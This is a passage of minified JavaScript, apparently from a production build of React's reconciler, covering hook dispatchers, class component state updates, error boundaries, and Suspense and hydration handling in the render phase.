o=L.T,c={};L.T=c,Yo(x,!1,e,t);try{var i=l(),r=L.S;if(r!==null&&r(c,i),i!==null&&typeof i=="object"&&typeof i.then=="function"){var d=A6(i,a);na(x,e,d,K0(x))}else na(x,e,a,K0(x))}catch(C){na(x,e,{then:function(){},status:"rejected",reason:C},K0())}finally{J.p=n,o!==null&&c.types!==null&&(o.types=c.types),L.T=o}}function y6(){}function j9(x,e,t,a){if(x.tag!==5)throw Error(b(476));var l=Ru(x).queue;Nu(x,l,e,ge,t===null?y6:function(){return Lu(x),t(a)})}function Ru(x){var e=x.memoizedState;if(e!==null)return e;e={memoizedState:ge,baseState:ge,baseQueue:null,queue:{pending:null,lanes:0,dispatch:null,lastRenderedReducer:Hx,lastRenderedState:ge},next:null};var t={};return e.next={memoizedState:t,baseState:t,baseQueue:null,queue:{pending:null,lanes:0,dispatch:null,lastRenderedReducer:Hx,lastRenderedState:t},next:null},x.memoizedState=e,x=x.alternate,x!==null&&(x.memoizedState=e),e}function Lu(x){var e=Ru(x);e.next===null&&(e=x.alternate.memoizedState),na(x,e.next.queue,{},K0())}function jo(){return S0(va)}function Hu(){return f0().memoizedState}function Gu(){return f0().memoizedState}function g6(x){for(var e=x.return;e!==null;){switch(e.tag){case 24:case 3:var t=K0();x=ne(t);var a=oe(e,x,t);a!==null&&(H0(a,e,t),ta(a,e,t)),e={cache:bo()},x.payload=e;return}e=e.return}}function p6(x,e,t){var a=K0();t={lane:a,revertLane:0,gesture:null,action:t,hasEagerState:!1,eagerState:null,next:null},En(x)?Yu(e,t):(t=vo(x,e,t,a),t!==null&&(H0(t,x,a),Pu(t,e,a)))}function ju(x,e,t){var a=K0();na(x,e,t,a)}function na(x,e,t,a){var l={lane:a,revertLane:0,gesture:null,action:t,hasEagerState:!1,eagerState:null,next:null};if(En(x))Yu(e,l);else{var n=x.alternate;if(x.lanes===0&&(n===null||n.lanes===0)&&(n=e.lastRenderedReducer,n!==null))try{var o=e.lastRenderedState,c=n(o,t);if(l.hasEagerState=!0,l.eagerState=c,J0(c,o))return nn(x,e,l,0),e0===null&&ln(),!1}catch{}finally{}if(t=vo(x,e,l,a),t!==null)return H0(t,x,a),Pu(t,e,a),!0}return!1}function Yo(x,e,t,a){if(a={lane:2,revertLane:$o(),gesture:null,action:a,hasEagerState:!1,eagerState:null,next:null},En(x)){if(e)throw Error(b(479))}else e=vo(x,t,a,2),e!==null&&H0(e,x,2)}function En(x){var e=x.alternate;return x===j||e!==null&&e===j}function Yu(x,e){st=Rl=!0;var t=x.pending;t===null?e.next=e:(e.next=t.next,t.next=e),x.pending=e}function Pu(x,e,t){if((t&4194048)!==0){var a=e.lanes;a&=x.pendingLanes,t|=a,e.lanes=t,ki(x,t)}}var ma={readContext:S0,use:un,useCallback:r0,useContext:r0,useEffect:r0,useImperativeHandle:r0,useLayoutEffect:r0,useInsertionEffect:r0,useMemo:r0,useReducer:r0,useRef:r0,useState:r0,useDebugValue:r0,useDeferredValue:r0,useTransition:r0,useSyncExternalStore:r0,useId:r0,useHostTransitionStatus:r0,useFormState:r0,useActionState:r0,useOptimistic:r0,useMemoCache:r0,useCacheRefresh:r0};ma.useEffectEvent=r0;var qu={readContext:S0,use:un,useCallback:function(x,e){return _0().memoizedState=[x,e===void 0?null:e],x},useContext:S0,useEffect:S8,useImperativeHandle:function(x,e,t){t=t!=null?t.concat([x]):null,Al(4194308,4,Mu.bind(null,e,x),t)},useLayoutEffect:function(x,e){return Al(4194308,4,x,e)},useInsertionEffect:function(x,e){Al(4,2,x,e)},useMemo:function(x,e){var t=_0();e=e===void 0?null:e;var a=x();if(ze){Wx(!0);try{x()}finally{Wx(!1)}}return t.memoizedState=[a,e],a},useReducer:function(x,e,t){var a=_0();if(t!==void 0){var l=t(e);if(ze){Wx(!0);try{t(e)}finally{Wx(!1)}}}else l=e;return a.memoizedState=a.baseState=l,x={pending:null,lanes:0,dispatch:null,lastRenderedReducer:x,lastRenderedState:l},a.queue=x,x=x.dispatch=p6.bind(null,j,x),[a.memoizedState,x]},useRef:function(x){var e=_0();return x={current:x},e.memoizedState=x},useState:function(x){x=H9(x);var e=x.queue,t=ju.bind(null,j,e);return e.dispatch=t,[x.memoizedState,t]},useDebugValue:Ho,useDeferredValue:function(x,e){var t=_0();return Go(t,x,e)},useTransition:function(){var x=H9(!1);return x=Nu.bind(null,j,x.queue,!0,!1),_0().memoizedState=x,[!1,x]},useSyncExternalStore:function(x,e,t){var a=j,l=_0();if(X){if(t===void 0)throw Error(b(407));t=t()}else{if(t=e(),e0===null)throw Error(b(349));(q&127)!==0||Au(a,e,t)}l.memoizedState=t;var n={value:t,getSnapshot:e};return l.queue=n,S8(mu.bind(null,a,n,x),[x]),a.flags|=2048,mt(9,{destroy:void 0},Du.bind(null,a,n,t,e),null),t},useId:function(){var x=_0(),e=e0.identifierPrefix;if(X){var t=Dx,a=Ax;t=(a&~(1<<32-Z0(a)-1)).toString(32)+t,e="_"+e+"R_"+t,t=Ll++,0<t&&(e+="H"+t.toString(32)),e+="_"}else t=D6++,e="_"+e+"r_"+t.toString(32)+"_";return x.memoizedState=e},useHostTransitionStatus:jo,useFormState:g8,useActionState:g8,useOptimistic:function(x){var e=_0();e.memoizedState=e.baseState=x;var t={pending:null,lanes:0,dispatch:null,lastRenderedReducer:null,lastRenderedState:null};return e.queue=t,e=Yo.bind(null,j,!0,t),t.dispatch=e,[x,e]},useMemoCache:No,useCacheRefresh:function(){return _0().memoizedState=g6.bind(null,j)},useEffectEvent:function(x){var e=_0(),t={impl:x};return e.memoizedState=t,function(){if((K&2)!==0)throw Error(b(440));return t.impl.apply(void 0,arguments)}}},Po={readContext:S0,use:un,useCallback:_u,useContext:S0,useEffect:Lo,useImperativeHandle:zu,useInsertionEffect:Tu,useLayoutEffect:wu,useMemo:Uu,useReducer:Cl,useRef:Su,useState:function(){return Cl(Hx)},useDebugValue:Ho,useDeferredValue:function(x,e){var t=f0();return Ou(t,x0.memoizedState,x,e)},useTransition:function(){var x=Cl(Hx)[0],e=f0().memoizedState;return[typeof x=="boolean"?x:za(x),e]},useSyncExternalStore:Cu,useId:Hu,useHostTransitionStatus:jo,useFormState:p8,useActionState:p8,useOptimistic:function(x,e){var t=f0();return vu(t,x0,x,e)},useMemoCache:No,useCacheRefresh:Gu};Po.useEffectEvent=ku;var Qu={readContext:S0,use:un,useCallback:_u,useContext:S0,useEffect:Lo,useImperativeHandle:zu,useInsertionEffect:Tu,useLayoutEffect:wu,useMemo:Uu,useReducer:Kn,useRef:Su,useState:function(){return Kn(Hx)},useDebugValue:Ho,useDeferredValue:function(x,e){var t=f0();return x0===null?Go(t,x,e):Ou(t,x0.memoizedState,x,e)},useTransition:function(){var x=Kn(Hx)[0],e=f0().memoizedState;return[typeof x=="boolean"?x:za(x),e]},useSyncExternalStore:Cu,useId:Hu,useHostTransitionStatus:jo,useFormState:b8,useActionState:b8,useOptimistic:function(x,e){var t=f0();return x0!==null?vu(t,x0,x,e):(t.baseState=x,[x,t.queue.dispatch])},useMemoCache:No,useCacheRefresh:Gu};Qu.useEffectEvent=ku;function Jn(x,e,t,a){e=x.memoizedState,t=t(a,e),t=t==null?e:o0({},e,t),x.memoizedState=t,x.lanes===0&&(x.updateQueue.baseState=t)}var Y9={enqueueSetState:function(x,e,t){x=x._reactInternals;var a=K0(),l=ne(a);l.payload=e,t!=null&&(l.callback=t),e=oe(x,l,a),e!==null&&(H0(e,x,a),ta(e,x,a))},enqueueReplaceState:function(x,e,t){x=x._reactInternals;var a=K0(),l=ne(a);l.tag=1,l.payload=e,t!=null&&(l.callback=t),e=oe(x,l,a),e!==null&&(H0(e,x,a),ta(e,x,a))},enqueueForceUpdate:function(x,e){x=x._reactInternals;var t=K0(),a=ne(t);a.tag=2,e!=null&&(a.callback=e),e=oe(x,a,t),e!==null&&(H0(e,x,t),ta(e,x,t))}};function k8(x,e,t,a,l,n,o){return x=x.stateNode,typeof x.shouldComponentUpdate=="function"?x.shouldComponentUpdate(a,n,o):e.prototype&&e.prototype.isPureReactComponent?!Ba(t,a)||!Ba(l,n):!0}function T8(x,e,t,a){x=e.state,typeof e.componentWillReceiveProps=="function"&&e.componentWillReceiveProps(t,a),typeof e.UNSAFE_componentWillReceiveProps=="function"&&e.UNSAFE_componentWillReceiveProps(t,a),e.state!==x&&Y9.enqueueReplaceState(e,e.state,null)}function _e(x,e){var t=e;if("ref"in e){t={};for(var a in e)a!=="ref"&&(t[a]=e[a])}if(x=x.defaultProps){t===e&&(t=o0({},t));for(var l in x)t[l]===void 0&&(t[l]=x[l])}return t}function Xu(x){wl(x)}function Vu(x){console.error(x)}function Zu(x){wl(x)}function Hl(x,e){try{var t=x.onUncaughtError;t(e.value,{componentStack:e.stack})}catch(a){setTimeout(function(){throw a})}}function w8(x,e,t){try{var a=x.onCaughtError;a(t.value,{componentStack:t.stack,errorBoundary:e.tag===1?e.stateNode:null})}catch(l){setTimeout(function(){throw l})}}function P9(x,e,t){return t=ne(t),t.tag=3,t.payload={element:null},t.callback=function(){Hl(x,e)},t}function Ku(x){return x=ne(x),x.tag=3,x}function Ju(x,e,t,a){var l=t.type.getDerivedStateFromError;if(typeof l=="function"){var n=a.value;x.payload=function(){return l(n)},x.callback=function(){w8(e,t,a)}}var o=t.stateNode;o!==null&&typeof o.componentDidCatch=="function"&&(x.callback=function(){w8(e,t,a),typeof l!="function"&&(ce===null?ce=new Set([this]):ce.add(this));var c=a.stack;this.componentDidCatch(a.value,{componentStack:c!==null?c:""})})}function b6(x,e,t,a,l){if(t.flags|=32768,a!==null&&typeof a=="object"&&typeof a.then=="function"){if(e=t.alternate,e!==null&&St(e,t,l,!0),t=$0.current,t!==null){switch(t.tag){case 31:case 13:return cx===null?ql():t.alternate===null&&E0===0&&(E0=3),t.flags&=-257,t.flags|=65536,t.lanes=l,a===Ul?t.flags|=16384:(e=t.updateQueue,e===null?t.updateQueue=new Set([a]):e.add(a),c9(x,a,l)),!1;case 22:return t.flags|=65536,a===Ul?t.flags|=16384:(e=t.updateQueue,e===null?(e={transitions:null,markerInstances:null,retryQueue:new Set([a])},t.updateQueue=e):(t=e.retryQueue,t===null?e.retryQueue=new Set([a]):t.add(a)),c9(x,a,l)),!1}throw Error(b(435,t.tag))}return c9(x,a,l),ql(),!1}if(X)return e=$0.current,e!==null?((e.flags&65536)===0&&(e.flags|=256),e.flags|=65536,e.lanes=l,a!==w9&&(x=Error(b(422),{cause:a}),Ca(nx(x,t)))):(a!==w9&&(e=Error(b(423),{cause:a}),Ca(nx(e,t))),x=x.current.alternate,x.flags|=65536,l&=-l,x.lanes|=l,a=nx(a,t),l=P9(x.stateNode,a,l),Zn(x,l),E0!==4&&(E0=2)),!1;var n=Error(b(520),{cause:a});if(n=nx(n,t),ia===null?ia=[n]:ia.push(n),E0!==4&&(E0=2),e===null)return!0;a=nx(a,t),t=e;do{switch(t.tag){case 3:return t.flags|=65536,x=l&-l,t.lanes|=x,x=P9(t.stateNode,a,x),Zn(t,x),!1;case 1:if(e=t.type,n=t.stateNode,(t.flags&128)===0&&(typeof e.getDerivedStateFromError=="function"||n!==null&&typeof n.componentDidCatch=="function"&&(ce===null||!ce.has(n))))return t.flags|=65536,l&=-l,t.lanes|=l,l=Ku(l),Ju(l,x,t,a),Zn(t,l),!1}t=t.return}while(t!==null);return!1}var qo=Error(b(461)),A0=!1;function g0(x,e,t,a){e.child=x===null?ru(e,null,t,a):Me(e,x.child,t,a)}function M8(x,e,t,a,l){t=t.render;var n=e.ref;if("ref"in a){var o={};for(var c in a)c!=="ref"&&(o[c]=a[c])}else o=a;return we(e),a=zo(x,e,t,o,n,l),c=_o(),x!==null&&!A0?(Uo(x,e,l),Gx(x,e,l)):(X&&c&&go(e),e.flags|=1,g0(x,e,a,l),e.child)}function z8(x,e,t,a,l){if(x===null){var n=t.type;return typeof n=="function"&&!yo(n)&&n.defaultProps===void 0&&t.compare===null?(e.tag=15,e.type=n,$u(x,e,n,a,l)):(x=Bl(t.type,null,a,e,e.mode,l),x.ref=e.ref,x.return=e,e.child=x)}if(n=x.child,!Qo(x,l)){var o=n.memoizedProps;if(t=t.compare,t=t!==null?t:Ba,t(o,a)&&x.ref===e.ref)return Gx(x,e,l)}return e.flags|=1,x=Ux(n,a),x.ref=e.ref,x.return=e,e.child=x}function $u(x,e,t,a,l){if(x!==null){var n=x.memoizedProps;if(Ba(n,a)&&x.ref===e.ref)if(A0=!1,e.pendingProps=a=n,Qo(x,l))(x.flags&131072)!==0&&(A0=!0);else return e.lanes=x.lanes,Gx(x,e,l)}return q9(x,e,t,a,l)}function Wu(x,e,t,a){var l=a.children,n=x!==null?x.memoizedState:null;if(x===null&&e.stateNode===null&&(e.stateNode={_visibility:1,_pendingMarkers:null,_retryCache:null,_transitions:null}),a.mode==="hidden"){if((e.flags&128)!==0){if(n=n!==null?n.baseLanes|t:t,x!==null){for(a=e.child=x.child,l=0;a!==null;)l=l|a.lanes|a.childLanes,a=a.sibling;a=l&~n}else a=0,e.child=null;return _8(x,e,n,t,a)}if((t&536870912)!==0)e.memoizedState={baseLanes:0,cachePool:null},x!==null&&dl(e,n!==null?n.cachePool:null),n!==null?h8(e,n):R9(),fu(e);else return a=e.lanes=536870912,_8(x,e,n!==null?n.baseLanes|t:t,t,a)}else n!==null?(dl(e,n.cachePool),h8(e,n),Jx(e),e.memoizedState=null):(x!==null&&dl(e,null),R9(),Jx(e));return g0(x,e,l,t),e.child}function Jt(x,e){return x!==null&&x.tag===22||e.stateNode!==null||(e.stateNode={_visibility:1,_pendingMarkers:null,_retryCache:null,_transitions:null}),e.sibling}function _8(x,e,t,a,l){var n=So();return n=n===null?null:{parent:C0._currentValue,pool:n},e.memoizedState={baseLanes:t,cachePool:n},x!==null&&dl(e,null),R9(),fu(e),x!==null&&St(x,e,a,!0),e.childLanes=l,null}function Dl(x,e){return e=Gl({mode:e.mode,children:e.children},x.mode),e.ref=x.ref,x.child=e,e.return=x,e}function U8(x,e,t){return Me(e,x.child,null,t),x=Dl(e,e.pendingProps),x.flags|=2,P0(e),e.memoizedState=null,x}function S6(x,e,t){var a=e.pendingProps,l=(e.flags&128)!==0;if(e.flags&=-129,x===null){if(X){if(a.mode==="hidden")return x=Dl(e,a),e.lanes=536870912,Jt(null,x);if(L9(e),(x=n0)?(x=qr(x,ox),x=x!==null&&x.data==="&"?x:null,x!==null&&(e.memoizedState={dehydrated:x,treeContext:se!==null?{id:Ax,overflow:Dx}:null,retryLane:536870912,hydrationErrors:null},t=au(x),t.return=e,e.child=t,b0=e,n0=null)):x=null,x===null)throw fe(e);return e.lanes=536870912,null}return Dl(e,a)}var n=x.memoizedState;if(n!==null){var o=n.dehydrated;if(L9(e),l)if(e.flags&256)e.flags&=-257,e=U8(x,e,t);else if(e.memoizedState!==null)e.child=x.child,e.flags|=128,e=null;else throw Error(b(558));else if(A0||St(x,e,t,!1),l=(t&x.childLanes)!==0,A0||l){if(a=e0,a!==null&&(o=Ti(a,t),o!==0&&o!==n.retryLane))throw n.retryLane=o,Re(x,o),H0(a,x,o),qo;ql(),e=U8(x,e,t)}else x=n.treeContext,n0=ix(o.nextSibling),b0=e,X=!0,le=null,ox=!1,x!==null&&nu(e,x),e=Dl(e,a),e.flags|=4096;return e}return x=Ux(x.child,{mode:a.mode,children:a.children}),x.ref=e.ref,e.child=x,x.return=e,x}function ml(x,e){var t=e.ref;if(t===null)x!==null&&x.ref!==null&&(e.flags|=4194816);else{if(typeof t!="function"&&typeof t!="object")throw Error(b(284));(x===null||x.ref!==t)&&(e.flags|=4194816)}}function q9(x,e,t,a,l){return we(e),t=zo(x,e,t,a,void 0,l),a=_o(),x!==null&&!A0?(Uo(x,e,l),Gx(x,e,l)):(X&&a&&go(e),e.flags|=1,g0(x,e,t,l),e.child)}function O8(x,e,t,a,l,n){return we(e),e.updateQueue=null,t=du(e,a,t,l),Bu(x),a=_o(),x!==null&&!A0?(Uo(x,e,n),Gx(x,e,n)):(X&&a&&go(e),e.flags|=1,g0(x,e,t,n),e.child)}function N8(x,e,t,a,l){if(we(e),e.stateNode===null){var n=at,o=t.contextType;typeof o=="object"&&o!==null&&(n=S0(o)),n=new t(a,n),e.memoizedState=n.state!==null&&n.state!==void 0?n.state:null,n.updater=Y9,e.stateNode=n,n._reactInternals=e,n=e.stateNode,n.props=a,n.state=e.memoizedState,n.refs={},To(e),o=t.contextType,n.context=typeof o=="object"&&o!==null?S0(o):at,n.state=e.memoizedState,o=t.getDerivedStateFromProps,typeof o=="function"&&(Jn(e,t,o,a),n.state=e.memoizedState),typeof t.getDerivedStateFromProps=="function"||typeof n.getSnapshotBeforeUpdate=="function"||typeof n.UNSAFE_componentWillMount!="function"&&typeof n.componentWillMount!="function"||(o=n.state,typeof n.componentWillMount=="function"&&n.componentWillMount(),typeof n.UNSAFE_componentWillMount=="function"&&n.UNSAFE_componentWillMount(),o!==n.state&&Y9.enqueueReplaceState(n,n.state,null),la(e,a,n,l),aa(),n.state=e.memoizedState),typeof n.componentDidMount=="function"&&(e.flags|=4194308),a=!0}else if(x===null){n=e.stateNode;var c=e.memoizedProps,i=_e(t,c);n.props=i;var r=n.context,d=t.contextType;o=at,typeof d=="object"&&d!==null&&(o=S0(d));var C=t.getDerivedStateFromProps;d=typeof C=="function"||typeof n.getSnapshotBeforeUpdate=="function",c=e.pendingProps!==c,d||typeof n.UNSAFE_componentWillReceiveProps!="function"&&typeof n.componentWillReceiveProps!="function"||(c||r!==o)&&T8(e,n,a,o),Vx=!1;var f=e.memoizedState;n.state=f,la(e,a,n,l),aa(),r=e.memoizedState,c||f!==r||Vx?(typeof C=="function"&&(Jn(e,t,C,a),r=e.memoizedState),(i=Vx||k8(e,t,i,a,f,r,o))?(d||typeof n.UNSAFE_componentWillMount!="function"&&typeof n.componentWillMount!="function"||(typeof n.componentWillMount=="function"&&n.componentWillMount(),typeof n.UNSAFE_componentWillMount=="function"&&n.UNSAFE_componentWillMount()),typeof n.componentDidMount=="function"&&(e.flags|=4194308)):(typeof n.componentDidMount=="function"&&(e.flags|=4194308),e.memoizedProps=a,e.memoizedState=r),n.props=a,n.state=r,n.context=o,a=i):(typeof n.componentDidMount=="function"&&(e.flags|=4194308),a=!1)}else{n=e.stateNode,O9(x,e),o=e.memoizedProps,d=_e(t,o),n.props=d,C=e.pendingProps,f=n.context,r=t.contextType,i=at,typeof r=="object"&&r!==null&&(i=S0(r)),c=t.getDerivedStateFromProps,(r=typeof c=="function"||typeof n.getSnapshotBeforeUpdate=="function")||typeof n.UNSAFE_componentWillReceiveProps!="function"&&typeof n.componentWillReceiveProps!="function"||(o!==C||f!==i)&&T8(e,n,a,i),Vx=!1,f=e.memoizedState,n.state=f,la(e,a,n,l),aa();var A=e.memoizedState;o!==C||f!==A||Vx||x!==null&&x.dependencies!==null&&_l(x.dependencies)?(typeof c=="function"&&(Jn(e,t,c,a),A=e.memoizedState),(d=Vx||k8(e,t,d,a,f,A,i)||x!==null&&x.dependencies!==null&&_l(x.dependencies))?(r||typeof n.UNSAFE_componentWillUpdate!="function"&&typeof n.componentWillUpdate!="function"||(typeof n.componentWillUpdate=="function"&&n.componentWillUpdate(a,A,i),typeof n.UNSAFE_componentWillUpdate=="function"&&n.UNSAFE_componentWillUpdate(a,A,i)),typeof n.componentDidUpdate=="function"&&(e.flags|=4),typeof n.getSnapshotBeforeUpdate=="function"&&(e.flags|=1024)):(typeof n.componentDidUpdate!="function"||o===x.memoizedProps&&f===x.memoizedState||(e.flags|=4),typeof n.getSnapshotBeforeUpdate!="function"||o===x.memoizedProps&&f===x.memoizedState||(e.flags|=1024),e.memoizedProps=a,e.memoizedState=A),n.props=a,n.state=A,n.context=i,a=d):(typeof n.componentDidUpdate!="function"||o===x.memoizedProps&&f===x.memoizedState||(e.flags|=4),typeof n.getSnapshotBeforeUpdate!="function"||o===x.memoizedProps&&f===x.memoizedState||(e.flags|=1024),a=!1)}return n=a,ml(x,e),a=(e.flags&128)!==0,n||a?(n=e.stateNode,t=a&&typeof t.getDerivedStateFromError!="function"?null:n.render(),e.flags|=1,x!==null&&a?(e.child=Me(e,x.child,null,l),e.child=Me(e,null,t,l)):g0(x,e,t,l),e.memoizedState=n.state,x=e.child):x=Gx(x,e,l),x}function R8(x,e,t,a){return Te(),e.flags|=256,g0(x,e,t,a),e.child}var $n={dehydrated:null,treeContext:null,retryLane:0,hydrationErrors:null};function Wn(x){return{baseLanes:x,cachePool:cu()}}function In(x,e,t){return x=x!==null?x.childLanes&~t:0,e&&(x|=Q0),x}function Iu(x,e,t){var a=e.pendingProps,l=!1,n=(e.flags&128)!==0,o;if((o=n)||(o=x!==null&&x.memoizedState===null?!1:(s0.current&2)!==0),o&&(l=!0,e.flags&=-129),o=(e.flags&32)!==0,e.flags&=-33,x===null){if(X){if(l?Kx(e):Jx(e),(x=n0)?(x=qr(x,ox),x=x!==null&&x.data!=="&"?x:null,x!==null&&(e.memoizedState={dehydrated:x,treeContext:se!==null?{id:Ax,overflow:Dx}:null,retryLane:536870912,hydrationErrors:null},t=au(x),t.return=e,e.child=t,b0=e,n0=null)):x=null,x===null)throw fe(e);return lo(x)?e.lanes=32:e.lanes=536870912,null}var c=a.children;return a=a.fallback,l?(Jx(e),l=e.mode,c=Gl({mode:"hidden",children:c},l),a=pe(a,l,t,null),c.return=e,a.return=e,c.sibling=a,e.child=c,a=e.child,a.memoizedState=Wn(t),a.childLanes=In(x,o,t),e.memoizedState=$n,Jt(null,a)):(Kx(e),Q9(e,c))}var i=x.memoizedState;if(i!==null&&(c=i.dehydrated,c!==null)){if(n)e.flags&256?(Kx(e),e.flags&=-257,e=x9(x,e,t)):e.memoizedState!==null?(Jx(e),e.child=x.child,e.flags|=128,e=null):(Jx(e),c=a.fallback,l=e.mode,a=Gl({mode:"visible",children:a.children},l),c=pe(c,l,t,null),c.flags|=2,a.return=e,c.return=e,a.sibling=c,e.child=a,Me(e,x.child,null,t),a=e.child,a.memoizedState=Wn(t),a.childLanes=In(x,o,t),e.memoizedState=$n,e=Jt(null,a));else if(Kx(e),lo(c)){if(o=c.nextSibling&&c.nextSibling.dataset,o)var r=o.dgst;o=r,a=Error(b(419)),a.stack="",a.digest=o,Ca({value:a,source:null,stack:null}),e=x9(x,e,t)}else if(A0||St(x,e,t,!1),o=(t&x.childLanes)!==0,A0||o){if(o=e0,o!==null&&(a=Ti(o,t),a!==0&&a!==i.retryLane))throw i.retryLane=a,Re(x,a),H0(o,x,a),qo;ao(c)||ql(),e=x9(x,e,t)}else ao(c)?(e.flags|=192,e.child=x.child,e=null):(x=i.treeContext,n0=ix(c.nextSibling),b0=e,X=!0,le=null,ox=!1,x!==null&&nu(e,x),e=Q9(e,a.children),e.flags|=4096);return e}return l?(Jx(e),c=a.fallback,l=e.mode,i=x.child,r=i.sibling,a=Ux(i,{mode:"hidden",children:a.children}),a.subtreeFlags=i.subtreeFlags&65011712,r!==null?c=Ux(r,c):(c=pe(c,l,t,null),c.flags|=2),c.return=e,a.return=e,a.sibling=c,e.child=a,Jt(null,a),a=e.child,c=x.child.memoizedState,c===null?c=Wn(t):(l=c.cachePool,l!==null?(i=C0._currentValue,l=l.parent!==i?{parent:i,pool:i}:l):l=cu(),c={baseLanes:c.baseLanes|t,cachePool:l}),a.memoizedState=c,a.childLanes=In(x,o,t),e.memoizedState=$n,Jt(x.child,a)):(Kx(e),t=x.child,x=t.sibling,t=Ux(t,{mode:"visible",children:a.children}),t.return=e,t.sibling=null,x!==null&&(o=e.deletions,o===null?(e.deletions=[x],e.flags|=16):o.push(x)),e.child=t,e.memoizedState=null,t)}function Q9(x,e){return e=Gl({mode:"visible",children:e},x.mode),e.return=x,x.child=e}function Gl(x,e){return x=q0(22,x,null,e),x.lanes=0,x}function x9(x,e,t){return Me(e,x.child,null,t),x=Q9(e,e.pendingProps.children),x.flags|=2,e.memoizedState=null,x}function L8(x,e,t){x.lanes|=e;var a=x.alternate;a!==null&&(a.lanes|=e),z9(x.return,e,t)}function e9(x,e,t,a,l,n){var o=x.memoizedState;o===null?x.memoizedState={isBackwards:e,rendering:null,renderingStartTime:0,last:a,tail:t,tailMode:l,treeForkCount:n}:(o.isBackwards=e,o.rendering=null,o.renderingStartTime=0,o.last=a,o.tail=t,o.tailMode=l,o.treeForkCount=n)}function xr(x,e,t){var a=e.pendingProps,l=a.revealOrder,n=a.tail;a=a.children;var o=s0.current,c=(o&2)!==0;if(c?(o=o&1|2,e.flags|=128):o&=1,t0(s0,o),g0(x,e,a,t),a=X?da:0,!c&&x!==null&&(x.flags&128)!==0)x:for(x=e.child;x!==null;){if(x.tag===13)x.memoizedState!==null&&L8(x,t,e);else if(x.tag===19)L8(x,t,e);else if(x.child!==null){x.child.return=x,x=x.child;continue}if(x===e)break x;for(;x.sibling===null;){if(x.return===null||x.return===e)break x;x=x.return}x.sibling.return=x.return,x=x.sibling}switch(l){case"forwards":for(t=e.child,l=null;t!==null;)x=t.alternate,x!==null&&Nl(x)===null&&(l=t),t=t.sibling;t=l,t===null?(l=e.child,e.child=null):(l=t.sibling,t.sibling=null),e9(e,!1,l,t,n,a);break;case"backwards":case"unstable_legacy-backwards":for(t=null,l=e.child,e.child=null;l!==null;){if(x=l.alternate,x!==null&&Nl(x)===null){e.child=l;break}x=l.sibling,l.sibling=t,t=l,l=x}e9(e,!0,t,null,n,a);break;case"together":e9(e,!1,null,null,void 0,a);break;default:e.memoizedState=null}return e.child}function Gx(x,e,t){if(x!==null&&(e.dependencies=x.dependencies),de|=e.lanes,(t&e.childLanes)===0)if(x!==null){if(St(x,e,t,!1),(t&e.childLanes)===0)return null}else return null;if(x!==null&&e.child!==x.child)throw Error(b(153));if(e.child!==null){for(x=e.child,t=Ux(x,x.pendingProps),e.child=t,t.return=e;x.sibling!==null;)x=x.sibling,t=t.sibling=Ux(x,x.pendingProps),t.return=e;t.sibling=null}return e.child}function Qo(x,e){return(x.lanes&e)!==0?!0:(x=x.dependencies,!!(x!==null&&_l(x)))}function k6(x,e,t){switch(e.tag){case 3:bl(e,e.stateNode.containerInfo),Zx(e,C0,x.memoizedState.cache),Te();break;case 27:case 5:m9(e);break;case 4:bl(e,e.stateNode.containerInfo);break;case 10:Zx(e,e.type,e.memoizedProps.value);break;case 31:if(e.memoizedState!==null)return e.flags|=128,L9(e),null;break;case 13:var a=e.memoizedState;if(a!==null)return a.dehydrated!==null?(Kx(e),e.flags|=128,null):(t&e.child.childLanes)!==0?Iu(x,e,t):(Kx(e),x=Gx(x,e,t),x!==null?x.sibling:null);Kx(e);break;case 19:var l=(x.flags&128)!==0;if(a=(t&e.childLanes)!==0,a||(St(x,e,t,!1),a=(t&e.childLanes)!==0),l){if(a)return xr(x,e,t);e.flags|=128}if(l=e.memoizedState,l!==null&&(l.rendering=null,l.tail=null,l.lastEffect=null),t0(s0,s0.current),a)break;return null;case 22:return e.lanes=0,Wu(x,e,t,e.pendingProps);case 24:Zx(e,C0,x.memoizedState.cache)}return Gx(x,e,t)}function er(x,e,t){if(x!==null)if(x.memoizedProps!==e.pendingProps)A0=!0;else{if(!Qo(x,t)&&(e.flags&128)===0)return A0=!1,k6(x,e,t);A0=(x.flags&131072)!==0}else A0=!1,X&&(e.flags&1048576)!==0&&lu(e,da,e.index);switch(e.lanes=0,e.tag){case 16:x:{var a=e.pendingProps;if(x=ve(e.elementType),e.type=x,typeof x=="function")yo(x)?(a=_e(x,a),e.tag=1,e=N8(null,e,x,a,t)):(e.tag=0,e=q9(null,e,x,a,t));else{if(x!=null){var l=x.$$typeof;if(l===io){e.tag=11,e=M8(null,e,x,a,t);break x}else if(l===uo){e.tag=14,e=z8(null,e,x,a,t);break x}}throw e=A9(x)||x,Error(b(306,e,""))}}return e;case 0:return q9(x,e,e.type,e.pendingProps,t);case 1:return a=e.type,l=_e(a,e.pendingProps),N8(x,e,a,l,t);case 3:x:{if(bl(e,e.stateNode.containerInfo),x===null)throw Error(b(387));a=e.pendingProps;var n=e.memoizedState;l=n.element,O9(x,e),la(e,a,null,t);var o=e.memoizedState;if(a=o.cache,Zx(e,C0,a),a!==n.cache&&_9(e,[C0],t,!0),aa(),a=o.element,n.isDehydrated)if(n={element:a,isDehydrated:!1,cache:o.cache},e.updateQueue.baseState=n,e.memoizedState=n,e.flags&256){e=R8(x,e,a,t);break x}else if(a!==l){l=nx(Error(b(424)),e),Ca(l),e=R8(x,e,a,t);break x}else{switch(x=e.stateNode.containerInfo,x.nodeType){case 9:x=x.body;break;default:x=x.nodeName==="HTML"?x.ownerDocument.body:x}for(n0=ix(x.firstChild),b0=e,X=!0,le=null,ox=!0,t=ru(e,null,a,t),e.child=t;t;)t.flags=t.flags&-3|4096,t=t.sibling}else{if(Te(),a===l){e=Gx(x,e,t);break x}g0(x,e,a,t)}e=e.child}return e;case 26:return ml(x,e),x===null?(t=oi(e.type,null,e.pendingProps,null))?e.memoizedState=t:X||(t=e.type,x=e.pendingProps,a=Zl(ae.current).createElement(t),a[p0]=e,a[G0]=x,k0(a,t,x),v0(a),e.stateNode=a):e.memoizedState=oi(e.type,x.memoizedProps,e.pendingProps,x.memoizedState),null;case 27:return m9(e),x===null&&X&&(a=e.stateNode=Qr(e.type,e.pendingProps,ae.current),b0=e,ox=!0,l=n0,Ae(e.type)?(no=l,n0=ix(a.firstChild)):n0=l),g0(x,e,e.pendingProps.children,t),ml(x,e),x===null&&(e.flags|=4194304),e.child;case 5:return 